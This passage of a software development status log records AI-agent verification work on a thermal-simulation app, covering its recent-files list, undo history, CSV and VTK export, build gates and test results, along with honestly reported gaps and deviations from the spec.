- `npm run gates:web`: not run, no file under `src/`, `validation/`, `scripts/` or the package files changed.

Not executed here: `git submodule update --init --recursive native/third_party/CoolProp` (the worktree already has the submodule files, so the fetch was not repeated), and a configure from a CoolProp tree with no generated headers (the proof directory reused the headers already generated in the shared submodule tree, so the Python step did not run); the `cryostudio` window (no display session was used); builds on other distributions or an x86-64 Linux machine; the same flag check on w64devkit.

### 1A.3 — Recent files and state directory (2026-11-21)

Branch `agent/e17/1a.3-recent-files`, based on `8904c276`. The existing document hooks record successful Open, Open Recent, Save and Save As operations. Successful staged `--open` records its path at startup. Open Recent uses the existing deferred prompt and removes an entry when its target is confirmed missing. The list keeps ten normalized UTF-8 paths, writes `recent.json` atomically, and applies Windows ordinal case-insensitive comparison. The explicit state override supports Unicode on Windows and opts frame-limited runs into recent state. Default state follows D-E17-12. The changes touch no E17-F1-owned header.

- Windows, w64devkit GCC 16.1, focused compiler flags `-O3 -DNDEBUG -std=c++20 -Wall -Wextra -Werror -ffp-contract=off`. Built `tests/cli_options_test.cpp` with `cli_options.cpp` directly and ran the resulting executable. `1A.3 standalone Windows CLI parser test exit 0`. The cases include missing and empty operands, quoting, aligned wide argv, mismatched count and flag, and invalid UTF-16.
- Built `tests/document_session_test.cpp` with `document_session.cpp` directly using the same flags, linked to unchanged native libraries built from `8904c276`, and ran it. `document_session: prompt policy, titles, hooks and recent files pass`. `1A.3 standalone Windows document session test exit 0`. The cases include wide APPDATA, a Unicode state path, case-insensitive deduplication, the ten-entry cap and order, reload, normalization of a mixed list, pruning on missing targets, malformed JSON and a write failure.
- Compiled `main.cpp` and `window_app.cpp` separately as Windows objects using the Release warnings and FP flags and the baseline generated headers. Both compiler commands exited 0.
- Review follow-up: `--state-dir` validates the original wide path when wide argv is available. The Windows code page can narrow fullwidth hyphens to ASCII `--`, so the regression supplies both spellings and checks that the UTF-8 path passes. A separate case checks rejection of an actual option in wide argv. Rebuilt and reran both standalone Windows executables. Each exited 0.
- Windows entry-point follow-up: `CommandLineToArgvW` splits arguments before the per-token `CP_ACP` conversion used by legacy options. A Windows command-line regression passes fullwidth hyphens, a quote and a reverse solidus in a quoted `--state-dir` operand and confirms later `--frames`, `--cpu-threads` and `--open` arguments survive. The standalone parser executable and the `main.cpp` compile both exited 0 with the same GCC flags.
- Superseded: the earlier "Pending on this branch" bullet (application link, native battery, POSIX runtime, window test) is closed by the Windows follow-up and the Linux evidence below. The first Windows run of `gpu::window_lifecycle` (combined verification `b919cb22`) failed because Vulkan saw no physical device (RTX 5080 code 43). After the driver moved to 621.01 that cleared, and a second failure, an expected recent path containing `native/..`, was fixed in `066f1ea`; the other session reports the complete window test passing afterwards. That is the Windows session's evidence, not re-run here. Web gates were not run because the step changes native code and its documentation only.

#### Linux verification and fixes (this machine, aarch64, GCC 13.3, `dev-linux-gcc`, 2026-11-23)

Two independent reviews of PR #103 (findings kept at `/home/jiachengliu/cryo-baseline/verify-100-103/findings-v103-bugs.md` and `findings-v103-spec.md`) and rulings 27 to 29 set the fixes, all committed on top of `066f1ea` plus the integration merge.

- `RecentFiles::load` opens only a regular file (`std::filesystem::status` with an error code), catches everything, and returns an empty list for anything else; invalid UTF-8 bytes are replaced before parsing so one bad entry drops only itself; an unparseable file gives an empty list. `persist` writes only when `recent.json` is absent or a regular file, so a directory, FIFO or other object is left alone and the list stays in memory with no error. A regular file that cannot be read is also left alone (beyond ruling 28, which is silent on it). A state folder this app creates gets mode 0700 on POSIX.
- `resolveStateDirectory` ignores a relative or empty `XDG_STATE_HOME` and gives an empty path for a relative or empty `HOME`.
- `DocumentSession::requestOpenRecent` (new) checks the target before queueing: a missing entry is reported through `showFileError`, dropped and persisted, and no prompt or before-replace hook runs. `window_app.cpp` `onOpenRecent` calls it. The failure-path removal in `replaceDocument` stays for a file that vanishes after the check.
- `window_lifecycle_e2e.cmake` sets `APPDATA`, `XDG_STATE_HOME` and `HOME` to a scratch folder before every case, and asserts at the end that no `CryoStudio` folder appeared under any default.
- Commands run: `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::document_session|cryostudio::cli_options|gpu::window_lifecycle'`: 100% passed, 3 of 3. `gates.sh <worktree> native` after the last code commit: `100% tests passed, 0 tests failed out of 249` and `native ctest gate PASSED`. `wincross.sh <worktree>`: `wincross compile check PASSED`. The first wincross run failed on an unused POSIX-only helper in the test (`-Werror=unused-function`); fixed by compiling it only off Windows, then both gates were re-run.
- Negative control (directory and FIFO): with a temporary edit that put the old `load()` body back into `document_session.cpp` (restored by copying the saved file, `cmp` identical, never committed), `cryostudio_document_session_test` printed `FAIL: recent.json as a directory loads as empty, no throw` (the old body throws `std::ios_base::failure`) and then the FIFO case blocked until `alarm(15)` killed the test with exit 142. Without the temporary edit the test exits 0.
- Negative control (ASCII case): with the POSIX `sameRecentPath` temporarily folding ASCII case, the test printed `FAIL: off Windows ASCII case twins are two entries` and `FAIL: off Windows file1 and file2 fell off the list, so file3 is last`. Restored.
- Real binary after the fix (DISPLAY=:1, llvmpipe): `--state-dir <dir with recent.json directory> --frames 2` and the same with a FIFO both exit 0 with `shutdown clean` (the old binary gave exit 134 and a hang); a `chmod 000` recent.json with two entries stays byte-identical after `--open`; an interactive run with `XDG_STATE_HOME=relstate` wrote `$HOME/.local/state/CryoStudio/recent.json` and nothing under `./relstate`; an interactive run with a directory at `$XDG_STATE_HOME/CryoStudio/recent.json` ran until the timeout (exit 124) instead of aborting.
- Review round 1 (blocking): the Open Recent submenu called `onOpenRecent` inside a range-for over `recentFiles.paths()`, and `requestOpenRecent` now erases a stale entry from that vector, so the loop read a destroyed element (ASan `container-overflow` in a probe of the same loop shape built with `-D_GLIBCXX_SANITIZE_VECTOR`). Fixed in `5b1cccb`: the menu records the chosen row and acts after the loop and `EndMenu`; `requestOpenRecent` and the internal `eraseRecentPath` take the path by value. Negative control: the probe (`scratchpad/nc/p/probe.cpp`, the loop shape linked against the branch's `document_session.cpp`) prints `ERROR: AddressSanitizer: container-overflow` when the callback runs inside the loop and `rows left 1` with no error when it runs after it. The unit case that passes `recent.paths()[0]` for a stale first row is an API guard only: it passes on the old signature too, because the overflow needs the menu's iteration. The menu itself is not driven in a GUI.
- Review round 1 (notes, fixed): a genuine U+FFFD in a valid UTF-8 `recent.json` is kept (only a repaired file drops U+FFFD entries; new test); `window_lifecycle_e2e.cmake` keeps `~/.Xauthority` reachable (sets `XAUTHORITY` when unset) before moving `HOME`, and uses a random scratch folder name per run; the README paragraph is re-wrapped. After `5b1cccb`: targeted ctest 3 of 3; `gates.sh native` `100% tests passed, 0 tests failed out of 249`, `native ctest gate PASSED`; `wincross.sh` `wincross compile check PASSED`.
- Recorded, accepted (beyond the spec): a `recent.json` over 8 MiB is treated as unparseable (empty list, replaced by the next record); a folder this app creates gets mode 0700 on POSIX, also for an explicit `--state-dir` (missing parents it creates keep the umask mode, and the leaf is briefly readable before the chmod); two public members were added, `RecentFiles::targetMissing` and `DocumentSession::requestOpenRecent`; the e2e scratch folder moved to a per-run random name. Not done (reviewer notes, optional): a FIFO swapped in between the `status()` check and the `ifstream` open in `load()` would still block (a narrow race); the "previous `recent.json` stays intact after a failed write" case and non-ASCII `XDG_STATE_HOME` or `HOME` cases from the Sonnet branch were not ported. Intermediate commit `23edbbd` does not compile under wincross (`-Werror=unused-function`); `7ce1a06` fixes it and the final tree passes, so squash on merge if bisectable Windows builds matter.
- Accepted deviations. `main.cpp` builds the Windows argument list from `GetCommandLineW` through `parseWindowsCommandLine`, which changes how every Windows flag is tokenized (ruling 29; the spec asked for `_wgetenv` and missed the command line). The README Open Recent and `--state-dir` text was written in 1A.3 although spec 1A assigns the README to 1A.6; 1A.6 extends it with the autosave location.
- Not executed here: the `_WIN32` branches (`_wgetenv`, `CompareStringOrdinal`, the wide command line, the Windows-only test cases) beyond the wincross compile; the Open Recent submenu and the stale-entry path in a GUI (the policy is unit-tested through `requestOpenRecent`, the deferred-selection fix is shown only by the loop-shape ASan probe, the menu is not driven); the manual walk-through.

### Verification of PRs #100 to #103 on Linux aarch64 (2026-11-23)

The second session (ruling 27) opened PRs #100 to #103 against the integration branch on 2026-11-21
with Windows evidence. They were verified here on 2026-11-23. This entry covers the E17 pair, #100
and #103, and the GPU test that failed on Windows; the E18 pair is in the E18 status file.

- Gates on each head as opened (`dc28b3f`, `f06ea52`, `84e05fe`, `066f1ea`): `100% tests passed, 0
  tests failed out of 249` and `wincross compile check PASSED` on every one. The four merged
  together: the same two results, and `npm run gates:web` passes (135 files, 2,072 tests, goldens
  check).
- Review: one Opus verifier per pull request (two for #103: spec and defects), then a second agent
  that tried to refute each blocking finding. None of the ten blocking findings was refuted. Full
  output: `/home/jiachengliu/cryo-baseline/verify-100-103/` on the build machine.
- #100 (GCC 16 `-Werror=array-bounds` false positive in `window_startup_test.cpp`): test-only, read
  by [F], merged as opened.
- #103 (1A.3): sound with fixes. Blocking: `recent.json` as a directory aborted startup (exit 134)
  and a FIFO hung it. The fixes, rulings 28 and 29, and the gates are in the 1A.3 entry above.
  Merged after the fix commits; the fix review ran two rounds.
- `gpu::plate_couple_parity` on Windows (the 0.5 mm self-rerun byte identity that failed there after
  the driver update): not reproduced here and not caused by the integration branch as far as this
  machine can show. No GPU, shader or conduction source differs between main at `195252e` and the
  integration tip; both builds give the same final-temperature hash, trajectory hash and per-solve
  CG counts on this path; the test passed 52 of 52 runs, some under load. Two weaknesses that
  predate E17 could produce the Windows result: `GpuBackend::solve` falls back to the CPU for one
  solve without the test checking `fallbackReason()`, and the readbacks into the staging buffers
  have no transfer-to-host memory barrier, which a unified-memory machine cannot show. The settling
  run is listed under "Outstanding for the owner" in the E17 kickoff.
- After the fixes, on the integration tree with all four merged: `100% tests passed, 0 tests failed
  out of 249` (log `native-ctest-20261123-111630.log`) and `wincross compile check PASSED`. The web
  gate was not re-run: no fix touched `src/`, `validation/`, `scripts/` or the package files.

### 1B.1 — History core with graph, ambient and plate slices (2026-11-24, branch `agent/e17/1b.1-history-core`, IN REVIEW)

Linux session, aarch64, GCC 13.3, `dev-linux-gcc`. Code commit `9d2c6a1`; this entry is the docs-only commit after it.

Scope taken from spec 1B's change table: `edit_history.hpp` and `edit_history.cpp` (DocumentSnapshot with the graph, ambient and plate slices, HistoryEntry, DocumentHistory, the byte estimates and the bounds; not the doc companion, not the workshop slice, not the physics key, not the settle helper); `app_state.cpp` (begin, commit, undo and redo replacing the PlateEditHistory methods, the marks in moveNode, deleteNode, deleteEdge, onConnect, addPart, updateNodeData and setAmbient and first thing in applyPlateToLoop, applyPlateLoopToLoop and applySecondaryLoopToEvaporator, the history clear in place of `plateEditHistory_.reset()` in `resetForDocumentReplace`, the serial, the plate wrappers; not `docGeneration_` or write-back, which are 1B.2, and not the plate-first order or the physics key, which are 1B.4); `app_state.hpp` (the whole [F] API with the spec's names, declared now); `native/libs/app/CMakeLists.txt` (source and test entries); `edit_history_test.cpp` (the graph cases). Not taken: `interaction.cpp`, `tube_inspector.cpp`, `interaction_test.cpp` (1B.3), `window_app.cpp`, `builder_view_model.*`, `chrome_state.hpp`, `top_bar.cpp` (1B.5), README, PLAN-v2, CLAUDE.md and AGENTS.md (1B.6).

What was built.

- `DocumentSnapshot` holds three shared immutable slices: `GraphSlice` (nodes, edges, their `graph_io::graphKey(…, includePositions=true)` built once at capture, and a byte estimate), `AmbientSlice` (T and relative humidity) and `PlateSlice` (the authored plate fields through `capturePlateAuthoring`, so through `copyPlateAuthoring` only, plus a byte estimate without geometry). An unchanged slice keeps its pointer. 1B.2 and 1B.3 each add one member and one compare and restore arm; the bookkeeping in `edit_history.cpp` (stacks, serial, trim, byte totals) does not change.
- Each history state is a `HistoryEntry`: the snapshot, the label and view of the edit that produced it, and its serial. `current` is the present state; `undo` and `redo` hold the others.
- `beginDocumentEdit` first refreshes `current` in place, so a change made outside a transaction never joins the next step. `commitDocumentEdit` pushes when a mark is set and a slice changed by value, or when `samePlateAuthoring` says the plate changed (today's Plate Lab rule, whose panels do not mark). Anything else refreshes `current` in place and keeps its label, view and serial. A step's label is the first `markUserEdit` label of the transaction, with the view at that mark. An unmarked plate step is labelled "Plate edit".
- Labels: "Move \<part>", "Delete \<part>", "Delete wire", "Connect \<part> to \<part>", "Add \<part>", "Edit \<part>", "Edit ambient", "Apply plate to loop", "Apply plate loop to loop", "Apply secondary loop to evaporator". The part noun is `partLabel` with the first letter lowered unless the label starts with an acronym ("condenser", "cold plate", "TXV", "cascade HX").
- Idle frames cost no capture and no key: the commit compares `cycleInputRevision`, node ids and positions, edge ids, the two ambient numbers bitwise, and `plateInputRevision` with the plate metadata (`samePlateMetadata`). Every graph data edit advances `cycleInputRevision`; a grep of `apps/` and `libs/app/src` found no code that writes node or edge data except through the AppState mutators.
- Serial: a counter that never resets. A pushing commit takes a new value, undo and redo restore the stored one, refreshes keep it, and a document replace takes a new one. A fresh `AppState` has serial 0. Nothing in the history calls `markDocumentSaved` or `markDocumentUnsaved`; `documentDirty()` stays the only dirty signal.
- Bounds: 64 undo entries; 128 MiB of distinct geometry over the undo and redo states (the `trimPlateHistory` rule); 16 MiB of distinct non-geometry slices from the estimates fixed at capture (graph: struct sizes plus the key and id lengths and line segments; plate: the struct plus its vectors and strings; ambient: 16 bytes). One undo entry is always kept. No clock and no randomness.
- Replace: `resetForDocumentReplace` calls `DocumentHistory::clear()` where it reset `plateEditHistory_`, so `loadDesign` and `newDesign` both clear the history, an open transaction and its mark. `setGraph` neither marks nor clears.
- Wrappers: `beginPlateEdit`, `commitPlateEdit`, `canUndoPlateEdit` and `canRedoPlateEdit` call the document methods; `undoPlateEdit` and `redoPlateEdit` commit, return false when the stack is empty, and otherwise call `undoEdit` or `redoEdit`. `cancelPlateEdit` stays plate-only. `plateEditHistoryStats()` maps from the document counters, so `captures` now counts all three slices.

Restore, staleness and revisions in this step (1B.4 replaces this part). Slices restore in the order graph, ambient, plate. A slice is restored only when it differs by value: graph by the stored keys, ambient bitwise, plate by `samePlateAuthoring`. Then, once:

- Graph restored (any value change, positions included): `cycleStale = true` and `invalidateGraphInputs()` (both input revisions advance), as `deleteNode`, `onConnect` and `updateNodeData` do. `advanceNodeCounter()` runs, which only raises the counter, and a `selectedNodeId` that names no restored node is cleared, as `deleteNode` does. `physicsChanged` is true. This is conservative: a pure layout undo also marks results stale, and a running solve started before it cannot publish. 1B.4 compares the physics key with the layout key to leave layout-only undos alone.
- Ambient restored with no graph change: `cycleStale = (cycleResult != nullptr)` and `++cycleInputRevision`, as `setAmbient` does. `physicsChanged` is true.
- Plate restored: today's Plate Lab restore without change: `copyPlateAuthoring`, bodies cleared without a raw import, `rederivePlateImport`, the plate result, its provenance and the loop result reset, then `applyLoadSources`, which advances `plateInputRevision` and rewrites a linked cold plate's Q through `updateNodeData`. The graph is then rechecked against the restored slice and `current` refreshed if `applyLoadSources` changed it. `plateChanged` is true.
- Results are never revived or dropped: `cycleResult` stays and is marked stale; the plate result is reset only when the plate changed. Undo with nothing to undo returns a default `RestoreReport`.

Commands and results.

- `cmake --preset dev-linux-gcc -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache` (new source and test), then `ninja -C native/build/dev-linux-gcc -j 8`: no warnings.
- `ctest --test-dir native/build/dev-linux-gcc -R 'app::edit_history|app::geometry_document|app::app_state|app::document_revision|plate_panel_model|plate_import' --output-on-failure`: `100% tests passed, 0 tests failed out of 6`. No test source other than the new `edit_history_test.cpp` is changed in the commit (`git show --stat 9d2c6a1`).
- Harness check: a temporary `check(false, …)` in the new test printed `FAIL: SANITY deliberate failure` and exit 1; restored by copying the saved file, never committed. The same run printed the budget case's figures: `depth=3 other=13511959` (three of eight moves of a 12,000-node graph kept, 13.5 MB).
- On commit `9d2c6a1`: `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: `100% tests passed, 0 tests failed out of 250`, `native ctest gate PASSED` (log `native-ctest-20261124-003326.log`). `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: `wincross compile check PASSED`. `gates:web` not run: no file under `src/`, `validation/`, `scripts/` or the package files changed. No golden, fixture or dump changed.

Acceptance tests in `app::edit_history`.

- Test 3: passes for the graph. onConnect `demo1-plate:out` to `demo1-cond:in` on the Workshop fixture commits true, the `syncToGraph` commit false, one entry labelled "Connect cold plate to condenser"; after undo `demo1-e-comp-cond` and `demo1-e-plate-comp` are back, the new edge id is absent and `graphKey` equals the pre-rewire graph. Deferred to 1B.3: the route check (3 waypoints, gauge 1/2, autoRouted false), because `syncToGraph` prunes the route and the workshop slice is 1B.3's.
- Test 4: passes. 200 `moveNode` calls in one transaction make one entry labelled "Move condenser"; 250 idle frames leave captures, key builds and plate JSON comparisons unchanged; frames with only `syncToGraph`, a `setEdgeLine` writeback write, `beginRunCycle` and `finishRunCycle` push nothing and keep the serial. The writeback tick is `setEdgeLine` called directly, not the debounced writeback object, which 1B.3's harness drives.
- Test 8: passes without the demo replace. 80 commits leave 64 entries and exactly 64 undos; serial K, edit, undo gives K, redo gives the successor; `loadDesign` leaves `canUndo` and `canRedo` false. Also checked: `newDesign` in the middle of an open transaction clears the history and closes the transaction (the demo path's `resetForDocumentReplace`, shell part in 1B.5); a new edit after undo drops redo and a new `addPart` gets a fresh id; `setGraph` neither marks nor clears.
- Recording rules: a mark with no value change pushes nothing (moveNode to the same position, setAmbient to the same values); an unmarked value change (`setEdgeLine`) pushes nothing, keeps the label and serial, and is folded into the top entry (redo returns it); the first label wins across `deleteEdge`, `addPart` and `updateNodeData` in one transaction; `markUserEdit` outside a transaction leaves no mark, and headless mutators capture nothing.
- Also: restore staleness for a data edit, a move, ambient and a plate edit as described above; `documentDirty()` false after undo to the loaded values and true after redo; the wrappers act on a marked graph edit; `applyPlateToLoop` is one step labelled "Apply plate to loop"; a refused apply marks and pushes nothing.
- Test 10 (this step's part): `app::geometry_document`, `app::app_state`, `cryostudio::plate_panel_model` and `cryostudio::plate_import` pass unedited, so do `app::document_revision` and the rest of the battery.
- Not this step's: tests 1 and 2 (1B.2), 5 and 7 (1B.3), 6 (1B.4), 9 and the demo-replace part of 8 (1B.5), 11 (manual, owner's Windows machine).

Findings for later steps.

- Interim shell behaviour until 1B.5. `window_app.cpp` still opens the Plate transaction every frame in every view, and those calls now open the document transaction. So Builder edits push steps, and Plate Lab's "Undo plate edit" (enabled only in Plate Lab) also undoes them. The restore there does not yet call `builderEditRestored`. Not driven in a GUI.
- Label of a Plate Lab load edit. `applyLoadSources` and `storeSourceBodies` in `loadmap.cpp` copy the plate total into a linked cold plate through `updateNodeData`, which marks "Edit cold plate". A load or body edit on a design with a linked cold plate is therefore labelled "Edit cold plate", not "Plate edit", unless the Plate Lab shell marks first. 2B.4 (Plate Lab marks) or 1B.5 should mark at the panel. `loadmap.cpp` is not in this step's files.

Deviations from the spec, recorded.

- `RestoreReport` is in the public `app_state.hpp` and not in `edit_history.hpp`, so that callers can read the return type of `undoEdit` and `redoEdit`. This follows the task.
- The [F] header also gains `editHistoryStats()` (the spec names the type, not the accessor) and a private `restoreFromHistory(bool)`. `struct PlateEditHistory;` became `struct DocumentHistory;`. All are listed in E17-F1.
- Beyond the spec: a graph restore clears a dangling `selectedNodeId` and calls `advanceNodeCounter()`. An unmarked plate step is labelled "Plate edit".
- `physicsChanged` is conservative (any graph or ambient value change) until 1B.4, as the task directs.

### 1C.3 — Headless twin (2026-11-24, branch `agent/e17/1c.3-headless-twin`, IN REVIEW)

Built in worktree `/home/jiachengliu/cryo-wt/lane3`, preset `dev-linux-gcc`. The branch carried a draft from the run interrupted on 2026-11-17 (brief, cli_options, export code in both CLIs, `export_e2e.cmake`). Every line was read against the brief and the spec. The `cli_options` merge with 1A.3 keeps both sides (`--state-dir` and its Windows wide-argv overload are untouched; the export branches follow `--simulate-close-at`). Code commit `75c9420`; this entry is the docs-only evidence commit on top of it.

What the step built:

- `cli_options.{hpp,cpp}`: `std::string exportDir`, `std::string exportTime` (empty when absent). Strict: a missing or empty operand is a parseError (`--export-dir: expected a directory path`; `--export-time: expected YYYY-MM-DDTHH:MM:SSZ (UTC)`). `--export-time` is exactly 20 characters, `YYYY-MM-DDTHH:MM:SSZ`, digits in the digit places, literal `-`, `T`, `:`, `Z`, month 01-12, day 01-31, hour 00-23, minute and second 00-59, no calendar check; anything else is `--export-time: expected YYYY-MM-DDTHH:MM:SSZ (UTC), got '<value>'`. After the loop: `--export-dir and --export-time require --run-plate, --run-plate-loop or --run-cycle`, and `--export-time requires --export-dir`. Flag order does not matter.
- `plate_e2e_cli.cpp`: anonymous-namespace helpers `utcNowText()` (`gmtime_s` on `_WIN32`, `gmtime_r` elsewhere, used only without `--export-time`), `exportStampBase`, `writeExportFile` (binary, `<dir>/<table id>.csv`, one `plate-e2e: wrote <path>` line per file), `exportPlateTables` (the three plate tables; the one place 1C.4 adds `temperature_field.vtk`), `checkExportDir` (return 1 before any solve if the directory does not exist). Plain path: `submissionFingerprint(*plateRun)` right after `beginRunPlate`; export after the `--dump-plate-json` block and before the degraded gate, when `app.plate.result` is ok. Loop path: `submissionFingerprint(*loopRun)` right after `beginRunPlateLoop`; export after the `--dump-plate-loop-json` block, before the loop degraded gate and `--apply-loop-to-evaporator`, when the loop result and the station alias are ok.
- `cycle_cli.cpp`: same helpers (inside the CoolProp branch); `submissionFingerprint(*cycleRun)` right after `beginRunCycle`; export from the async result after the `async==sync` and `async.ok` gates and the `--dump-results-json` write, before `--check-golden`.
- `export_e2e.cmake` (new) and the two `add_test` registrations (labels `app;coolprop`, separate output roots under the build tree), README rows for the two flags.

Stamp sources as built (1C.5 mirrors these). All start from `buildIdentityStamp()`; `exported_utc` is `--export-time` or the UTC wall clock.

| Table | engine_version | input_hash | inputs_current | mesh | station |
| --- | --- | --- | --- | --- | --- |
| plate_summary, plate_channel_march, plate_sources (plain run) | `engineStamp(*app.plate.result)` | `submissionFingerprint(*plateRun)` | `app.plateResultCurrent()` | `meshDescriptor(*app.plate.result)` | none |
| the same three (loop run, hottest station) | `engineStamp(*app.plate.loopResult, *app.plate.result)` | `submissionFingerprint(*loopRun)` | `app.plateLoopResultCurrent()` | `meshDescriptor(*app.plate.result)` | `<branch id>/<station id>` at `app.plate.loopStationSelected`, branch-major walk of `app.plate.loopResult->branches` |
| cycle_state_points, cycle_summary | `engineStamp(async)` | `submissionFingerprint(*cycleRun)` | `async.ok && !app.cycleStale` | `kStampMeshNone` | none |

`plateSourcesCsv` takes `app.plate.resultPresentationProvenance` as a pointer (null when absent). The CLI never calls `finishRunCycle`, so `app.cycleResult` stays null.

Commands and the output relied on (all on the committed code tree `75c9420`):

- `cmake --preset dev-linux-gcc -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache`, then `ninja -C native/build/dev-linux-gcc -j 8`: builds.
- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::(cli_options|export_e2e_plate|export_e2e_cycle|plate_e2e_ui|cycle_demo2|plate_e2e_loop_parallel)' --output-on-failure`: `100% tests passed, 0 tests failed out of 6`. With `-V`: `export_e2e plate: PASS (input_hash fnv1a64:c5a347c6a8e349ab)` and `export_e2e cycle: PASS (10 state points, 2 loops)`.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane3 native`: `native build OK`, `100% tests passed, 0 tests failed out of 251`, `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261124-002230.log`). No ccache `region_editor_model` failure occurred.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane3`: `wincross compile check PASSED`. The objects `cycle_cli.cpp.obj` and `plate_e2e_cli.cpp.obj` in `native/build/wincross` are newer than the commit and each imports `_gmtime64_s`, so the `_WIN32` `gmtime_s` branch of `utcNowText()` in both files was compiled. Nothing was executed.
- `gates:web`: not run; nothing under `src/`, `validation/`, `scripts/` or the package files changed.
- Manual loop run: `cryostudio --open native/tests/fixtures/plate-e13-loop-2x1.design.json --plate-use-sample --run-plate-loop --export-dir <dir> --export-time 2026-01-01T00:00:00Z`: exit 0, `run-plate-loop ok=1 stations=2`, three files written. Stamp lines of `plate_summary.csv`: `# engine_version: plate-loop=plate-loop-0.1.0;e1-0.3.0`, `# input_hash: fnv1a64:8352c4fbcc29702e`, `# inputs_current: true`, `# mesh: uniform nx=60 ny=60 nz=8 dx_mm=1 solid_cells=23200`, `# station: b2/b2s1`, `# exported_utc: 2026-01-01T00:00:00Z`.
- Manual checks: `--export-dir` naming a missing directory exits 1 with `plate-e2e: --export-dir '<dir>' is not an existing directory` before any solve. A `--run-cycle` run of `demo2-cascade.json` without `--export-time` wrote `exported_utc` from the wall clock (the POSIX side of the `_WIN32` branch; test 11 runs it too).

Differences from the draft and brief:

- Test 10 passes `--plate-use-sample` on all three runs, as the brief says (the fixtures carry no mesh).
- `--plate-coupled` injects `--plate-solve-for` into its own copy of the input, so that override is not in `input_hash` (the spec fingerprints the request). Left as specified.
- Draft fixes: the cycle row count in `export_e2e.cmake` used a regex whose character class `[^\\n]` also excluded the letter `n`, and iterated whole lines as a CMake list; it now replaces `;`, `[` and `]` and splits on newlines. The loop export is guarded on `app.plate.loopResult` before it is dereferenced. `utcNowText()` in `cycle_cli.cpp` moved inside the CoolProp branch with its only caller.

Review fixes (code commit after `75c9420`, gates re-run on it): `--export-dir` and `--export-time` now reject an operand that starts with `--`, like `--state-dir` (two new `cli_options_test` cases); `export_e2e.cmake` skips `#` lines only before the column header, so a data row with a `#` in a label is counted. Native gate re-run: `100% tests passed, 0 tests failed out of 251`; wincross `PASSED`. Known and left alone: on Windows `--export-dir` comes from the ANSI argv (as `--open` and the `--dump-*` paths do), so a directory outside the ANSI code page would fail; for the Windows session or a later platform step.

Not yet executable: the `temperature_field.vtk` line check of test 10 (step 1C.4, [F] ruling 3). Not verified here: the `_WIN32` `gmtime_s` branch at runtime and the Windows ctest run of `export_e2e.cmake`.

### 1C.4 — VTK writer (2026-11-24, branch `agent/e17/1c.4-vtk-writer`, IN REVIEW)

Built in worktree `/home/jiachengliu/cryo-wt/lane3`, preset `dev-linux-gcc`, from `agent/e17/1c.3-headless-twin`. Code commit `5f98573`; this entry is the docs-only evidence commit on top of it. Review round 1 (approve, one should_fix) changed only docs (spec 1C line 3, described below); no code changed.

What the step built:

- `export_field_vtk.{hpp,cpp}` (new, namespace `cryostudio`): `std::optional<std::string> temperatureFieldVtk(const cryo::PlateSimResult&, const ExportStamp&)` (the entry point 1C.5 and the CLI call: `adaptiveFieldVtk` when `result.adaptive` is set, else `uniformFieldVtk`), and the two writers `uniformFieldVtk` and `adaptiveFieldVtk` with the same arguments. Also `kFieldVtkFileName = "temperature_field.vtk"`. nullopt only when there is no field: uniform with nx, ny or nz not positive or T or solid not exactly nx*ny*nz long; adaptive with a null `result.adaptive`. Title (line 2): `releaseLine() + " " + stamp.inputHash + " units=m,C"` cut to 255 bytes. The writer reads no other stamp field. Big-endian by shifts from the bit pattern; void cells and any NaN are written as the quiet NaN (`7FC00000` / `7FF8...`). Coordinates are the stored metres, unconverted. The adaptive heat-flux block is skipped for a zero-cell field (nothing to write).
- `plate_e2e_cli.cpp`: `writeExportFile` takes the file name; `exportPlateTables` writes `temperature_field.vtk` after the three CSV files through `temperatureFieldVtk` (both the plain and the loop path call it); a nullopt for an ok result prints `plate-e2e: export: the result has no temperature field ...` and returns 1. New stdout line: `plate-e2e: wrote <dir>/temperature_field.vtk`. Stamp code at the two call sites is untouched.
- `export_e2e.cmake`: plate-mode VTK checks (exists in all three directories, e1_a equals e1_b byte for byte, lines 1 and 4 of the e1 and e0 file, line 2 of the e1 file ends with the `plate_summary.csv` input_hash and ` units=m,C`), read with `file(STRINGS ... LIMIT_COUNT 4)`; header comment names the file; the ruling-3 comment is replaced. CMakeLists comments updated; `cryostudio_export_field_vtk_test` registered as `cryostudio::export_field_vtk` (cpu;app) beside the export_tables test. README `--export-dir` row reworded.
- `tests/export_field_vtk_test.cpp` (new, spec test 7 plus the brief's checks): 2x1x1 uniform (`DIMENSIONS 3 2 2`, first float `float(T0 - 273.15)`, second NaN `7FC00000`, solid `01 00`, ORIGIN and SPACING as `%.17g` metre values 0.01 0.02 0.03 and 0.001, a solver NaN with another payload gives the same bytes); adaptive (`POINTS 8 double`, first point equals the cell's min in metres, corner order, `CELLS 1 9` with the excluded cell skipped, ids 8, 0..7, `CELL_TYPES 1`, int32 11, T_C, is_body, heat flux divided by 1e4, no VECTORS block when a written cell lacks flux); title; determinism across stamps differing in exportedUtc and inputsCurrent; refusals. The adaptive field is a default-constructed `AdaptivePlateField`; no version string is pinned.

Commands and the output relied on (on the committed code tree `5f98573`):

- `cmake --preset dev-linux-gcc -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache`, `ninja -C native/build/dev-linux-gcc -j 8`: builds, `-Wall -Wextra -Werror`.
- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::(export_field_vtk|export_e2e_plate|export_e2e_cycle|export_tables|export_stamp|plate_e2e_ui)' --output-on-failure`: `100% tests passed, 0 tests failed out of 6`. With `-V` on `export_e2e_plate`: `export_e2e plate: PASS (input_hash fnv1a64:c5a347c6a8e349ab)`.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane3 native`: `native build OK`, `100% tests passed, 0 tests failed out of 252`, `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261124-004653.log`). No ccache `region_editor_model` failure occurred.
